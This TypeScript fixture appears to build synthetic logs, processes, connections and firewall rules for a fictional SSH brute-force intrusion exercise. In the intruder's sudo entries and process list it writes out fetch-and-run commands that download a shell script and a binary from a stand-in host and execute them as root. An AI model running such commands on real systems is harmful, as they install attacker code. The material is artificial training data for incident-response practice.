import { clock } from "../query";
import type { Conn, FwRule, LogEvent, Probe, Proc, SocAlert } from "../types";

/** Northwind Freight Ltd. All addresses are private or documentation ranges (RFC 1918, RFC 5737). */
export const HOST = "nfs-web01";
export const HOST_IP = "10.20.30.15";
export const DAY = "Dec 16";

export const SCANNER_IP = "10.20.9.5";
export const JUMP_IP = "10.20.8.34";
export const INTRUDER_IP = "198.51.100.23";
export const INTRUDER_ACCOUNT = "deploy";
export const INTRUDER_FAILURES = 38;
export const NOISY_IP = "203.0.113.50";
export const NOISY_FAILURES = 120;
export const OTHER_IP = "203.0.113.77";
export const OTHER_FAILURES = 15;
export const SCANNER_FAILURES = 12;
export const ADMIN_FAILURES = 2;

const NAMES = ["admin", "root", "ubuntu", "test", "oracle", "postgres", "pi", "git"];

let nextId = 1;

function auth(ts: number, action: "failed" | "accepted" | "session", user: string, ip: string, port: number, options: { method?: string; invalid?: boolean } = {}): LogEvent {
  const method = options.method ?? "password";
  const stamp = `${DAY} ${clock(ts)}`;
  const pid = 1000 + (ts % 7000);
  const head = `${stamp} ${HOST} sshd[${pid}]:`;
  let raw: string;
  if (action === "failed") raw = `${head} Failed password for ${options.invalid ? "invalid user " : ""}${user} from ${ip} port ${port} ssh2`;
  else if (action === "accepted") raw = `${head} Accepted ${method} for ${user} from ${ip} port ${port} ssh2`;
  else raw = `${stamp} ${HOST} sshd[${pid}]: pam_unix(sshd:session): session opened for user ${user}(uid=${user === "root" ? 0 : 1001}) by (uid=0)`;
  return {
    id: nextId++,
    ts,
    source: "linux_auth",
    host: HOST,
    fields: { action, user, src_ip: ip, src_port: String(port), method: action === "session" ? "" : method, invalid: options.invalid ? "yes" : "no", program: "sshd" },
    raw,
  };
}

function sudo(ts: number, user: string, command: string): LogEvent {
  return {
    id: nextId++,
    ts,
    source: "linux_auth",
    host: HOST,
    fields: { action: "sudo", user, src_ip: "", src_port: "", method: "", invalid: "no", program: "sudo" },
    raw: `${DAY} ${clock(ts)} ${HOST} sudo: ${user} : TTY=pts/0 ; PWD=/home/${user} ; USER=root ; COMMAND=${command}`,
  };
}

function build(): LogEvent[] {
  nextId = 1;
  const events: LogEvent[] = [];
  // A bot on the internet guesses names all morning. It never gets in.
  for (let i = 0; i < NOISY_FAILURES; i++) {
    const name = NAMES[i % NAMES.length];
    events.push(auth(8 * 3600 + 12 * 60 + i * 75, "failed", name, NOISY_IP, 40000 + i * 7, { invalid: name !== "root" }));
  }
  // A second address tries root a few times.
  for (let i = 0; i < OTHER_FAILURES; i++) events.push(auth(9 * 3600 + 41 * 60 + i * 40, "failed", "root", OTHER_IP, 51000 + i * 3));
  // The company's vulnerability scanner fails against a test account.
  for (let i = 0; i < SCANNER_FAILURES; i++) events.push(auth(9 * 3600 + 5 * 60 + i * 20, "failed", "scanner", SCANNER_IP, 33000 + i, {}));
  // An administrator mistypes twice on the jump host, then gets in.
  events.push(auth(9 * 3600 + 17 * 60 + 2, "failed", "ben.alvarez", JUMP_IP, 40122));
  events.push(auth(9 * 3600 + 17 * 60 + 9, "failed", "ben.alvarez", JUMP_IP, 40124));
  events.push(auth(9 * 3600 + 17 * 60 + 21, "accepted", "ben.alvarez", JUMP_IP, 40126));
  events.push(auth(9 * 3600 + 17 * 60 + 21, "session", "ben.alvarez", JUMP_IP, 40126));
  events.push(auth(8 * 3600 + 30 * 60, "accepted", "alice", JUMP_IP, 40010, { method: "publickey" }));
  // The attack that matters: 38 guesses at one real account, then a success.
  for (let i = 0; i < INTRUDER_FAILURES; i++) events.push(auth(10 * 3600 + 2 * 60 + 11 + i * 28, "failed", INTRUDER_ACCOUNT, INTRUDER_IP, 52100 + i * 2));
  events.push(auth(10 * 3600 + 21 * 60 + 14, "accepted", INTRUDER_ACCOUNT, INTRUDER_IP, 52180));
  events.push(auth(10 * 3600 + 21 * 60 + 14, "session", INTRUDER_ACCOUNT, INTRUDER_IP, 52180));
  events.push(sudo(10 * 3600 + 23 * 60 + 40, INTRUDER_ACCOUNT, "/usr/bin/curl -fsS http://192.0.2.99/x.sh -o /tmp/x.sh"));
  events.push(sudo(10 * 3600 + 24 * 60 + 5, INTRUDER_ACCOUNT, "/bin/bash /tmp/x.sh"));
  // Web traffic, so a search for everything is not only SSH.
  for (let i = 0; i < 8; i++) events.push({ id: 0, ts: 9 * 3600 + i * 600, source: "firewall", host: "nfs-fw01", fields: { action: "allow", src_ip: `203.0.113.${100 + i}`, dst_ip: HOST_IP, dst_port: "443", proto: "tcp" }, raw: `${DAY} ${clock(9 * 3600 + i * 600)} nfs-fw01 ACCEPT tcp 203.0.113.${100 + i} -> ${HOST_IP}:443` });
  events.sort((a, b) => a.ts - b.ts || a.id - b.id);
  return events.map((event, index) => ({ ...event, id: index + 1 }));
}

export const SSH_EVENTS = build();

export const SSH_ASSETS = [
  { ip: JUMP_IP, name: "nfs-jump01", note: "Administrator jump host. Admins connect from here with their own accounts." },
  { ip: SCANNER_IP, name: "nfs-scan01", note: "Vulnerability scanner. Runs authenticated scans against the server network on weekday mornings." },
  { ip: HOST_IP, name: HOST, note: "Public web server. Accounts: alice, ben.alvarez, deploy (used by the release pipeline), scanner (test account)." },
];

export const SSH_PROCESSES: Proc[] = [
  { pid: 1, ppid: 0, user: "root", cmd: "/sbin/init", started: "Dec 01" },
  { pid: 612, ppid: 1, user: "root", cmd: "/usr/sbin/sshd -D", started: "Dec 01" },
  { pid: 811, ppid: 1, user: "root", cmd: "nginx: master process /usr/sbin/nginx", started: "Dec 01" },
  { pid: 812, ppid: 811, user: "www-data", cmd: "nginx: worker process", started: "Dec 01" },
  { pid: 5201, ppid: 612, user: "root", cmd: "sshd: deploy [priv]", started: "10:21" },
  { pid: 5230, ppid: 5201, user: "deploy", cmd: "sshd: deploy@pts/0", started: "10:21" },
  { pid: 5231, ppid: 5230, user: "deploy", cmd: "-bash", started: "10:21" },
  { pid: 5290, ppid: 5231, user: "root", cmd: "sudo /bin/bash /tmp/x.sh", started: "10:24" },
  { pid: 5291, ppid: 5290, user: "root", cmd: "/bin/bash /tmp/x.sh", started: "10:24" },
  { pid: 5302, ppid: 5291, user: "root", cmd: "/usr/bin/curl -s http://192.0.2.99/a.bin", started: "10:24" },
];

export const SSH_CONNECTIONS: Conn[] = [
  { proto: "tcp", local: `${HOST_IP}:22`, remote: `${INTRUDER_IP}:52180`, state: "ESTABLISHED", pid: 5230 },
  { proto: "tcp", local: `${HOST_IP}:443`, remote: "203.0.113.104:49812", state: "ESTABLISHED", pid: 812 },
  { proto: "tcp", local: `${HOST_IP}:48210`, remote: "192.0.2.99:80", state: "ESTABLISHED", pid: 5302 },
  { proto: "tcp", local: `${HOST_IP}:22`, remote: `${JUMP_IP}:40126`, state: "ESTABLISHED", pid: 612 },
];

export const SSH_RULES: FwRule[] = [
  { id: 1, action: "allow", proto: "tcp", src: "10.20.8.0/24", dst: HOST_IP, port: "22", comment: "Admin network to SSH" },
  { id: 2, action: "allow", proto: "tcp", src: "any", dst: HOST_IP, port: "443", comment: "Public HTTPS" },
  { id: 3, action: "allow", proto: "tcp", src: "any", dst: HOST_IP, port: "80", comment: "Public HTTP (redirects to HTTPS)" },
  { id: 4, action: "allow", proto: "tcp", src: "any", dst: HOST_IP, port: "22", comment: "Contractor access (temporary, 2024)" },
];

export const SSH_PROBES: Probe[] = [
  { id: "admin-ssh", label: "Administrator from the jump host to SSH", proto: "tcp", src: JUMP_IP, dst: HOST_IP, port: 22 },
  { id: "public-https", label: "A customer to HTTPS", proto: "tcp", src: "203.0.113.104", dst: HOST_IP, port: 443 },
  { id: "intruder-ssh", label: `${INTRUDER_IP} to SSH`, proto: "tcp", src: INTRUDER_IP, dst: HOST_IP, port: 22 },
];

export const SSH_ALERTS: SocAlert[] = [];
